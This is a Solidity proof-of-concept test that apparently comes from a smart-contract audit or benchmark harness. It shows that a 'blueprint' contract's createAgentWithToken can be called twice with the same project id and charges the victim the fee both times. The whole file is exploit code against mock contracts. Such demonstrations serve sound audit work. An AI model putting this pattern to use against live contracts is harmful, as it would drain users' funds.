// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        uint256 fee = 1;
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), fee);

        mockToken.mint(victim, 100);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = bytes32(uint256(1));
        string memory proposal = "proposal";
        string memory url1 = "https://one.example";
        string memory url2 = "https://two.example";

        uint256 balBefore = mockToken.balanceOf(victim);

        vm.prank(victim);
        blueprint.createAgentWithToken(pid, proposal, address(0), url1, address(mockToken));

        vm.prank(victim);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                proposal,
                address(0),
                url2,
                address(mockToken)
            )
        );

        assertTrue(ok, "second request did not succeed");
        assertEq(mockToken.balanceOf(victim), balBefore - 2 * fee, "both fees were not charged");
    }
}
